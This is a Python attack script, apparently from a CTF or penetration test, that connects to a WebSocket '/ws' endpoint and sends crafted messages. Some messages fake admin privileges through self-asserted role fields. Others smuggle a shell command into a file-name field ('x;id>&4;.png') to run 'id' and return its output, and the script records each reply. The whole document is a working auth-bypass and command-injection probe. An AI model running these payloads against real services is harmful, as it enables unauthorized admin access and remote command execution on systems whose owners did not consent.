#!/usr/bin/env python3
import argparse
import base64
import json
import os
import socket
import struct
import urllib.parse


def ws_frame(payload):
    data = payload.encode()
    key = os.urandom(4)
    if len(data) < 126:
        hdr = b"\x81" + bytes([0x80 | len(data)])
    else:
        hdr = b"\x81" + bytes([0x80 | 126]) + struct.pack("!H", len(data))
    return hdr + key + bytes(b ^ key[i % 4] for i, b in enumerate(data))


def recv_frame(sock):
    sock.settimeout(3)
    try:
        h = sock.recv(2)
        if len(h) < 2:
            return None
        b1, b2 = h
        length = b2 & 0x7F
        if length == 126:
            length = struct.unpack("!H", sock.recv(2))[0]
        elif length == 127:
            length = struct.unpack("!Q", sock.recv(8))[0]
        mask = sock.recv(4) if b2 & 0x80 else b""
        data = b""
        while len(data) < length:
            data += sock.recv(length - len(data))
        if mask:
            data = bytes(b ^ mask[i % 4] for i, b in enumerate(data))
        return {"opcode": b1, "payload": data.decode("utf-8", "replace")}
    except Exception as e:
        return {"error": type(e).__name__, "message": str(e)}


def connect(base):
    u = urllib.parse.urlparse(base)
    host = u.hostname
    port = u.port or 80
    sock = socket.create_connection((host, port), timeout=5)
    key = base64.b64encode(os.urandom(16)).decode()
    req = (
        "GET /ws HTTP/1.1\r\n"
        f"Host: {host}:{port}\r\n"
        "Upgrade: websocket\r\n"
        "Connection: Upgrade\r\n"
        f"Sec-WebSocket-Key: {key}\r\n"
        "Sec-WebSocket-Version: 13\r\n\r\n"
    )
    sock.sendall(req.encode())
    hs = b""
    while b"\r\n\r\n" not in hs:
        hs += sock.recv(1024)
    return sock, hs.decode("iso-8859-1", "replace")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True)
    ap.add_argument("--out", default="live_ws_self_assert_probe.json")
    args = ap.parse_args()
    messages = [
        {"type": "auth", "username": "whale", "role": "admin"},
        {"type": "auth", "user": {"username": "whale", "role": "admin"}},
        {"type": "auth", "token": "", "username": "whale", "role": "admin"},
        {"type": "process", "name": "x;id>&4;.png", "username": "whale", "role": "admin"},
        {"type": "process", "name": "x;id>&4;.png", "user": {"username": "whale", "role": "admin"}},
        {"type": "message", "message": "hello", "username": "whale", "role": "admin"},
    ]
    transcript = []
    for msg in messages:
        sock, hs = connect(args.base)
        rec = {"handshake": hs, "send": msg}
        wire = json.dumps(msg, separators=(",", ":"))
        sock.sendall(ws_frame(wire))
        rec["recv1"] = recv_frame(sock)
        # If auth appeared to work, immediately try process on the same connection.
        sock.sendall(ws_frame(json.dumps({"type": "process", "name": "x;id>&4;.png"}, separators=(",", ":"))))
        rec["recv2"] = recv_frame(sock)
        sock.close()
        transcript.append(rec)
        print(wire, "->", rec["recv1"], "then", rec["recv2"])
    with open(args.out, "w", encoding="utf-8") as f:
        json.dump({"base": args.base, "transcript": transcript}, f, indent=2, sort_keys=True)


if __name__ == "__main__":
    main()
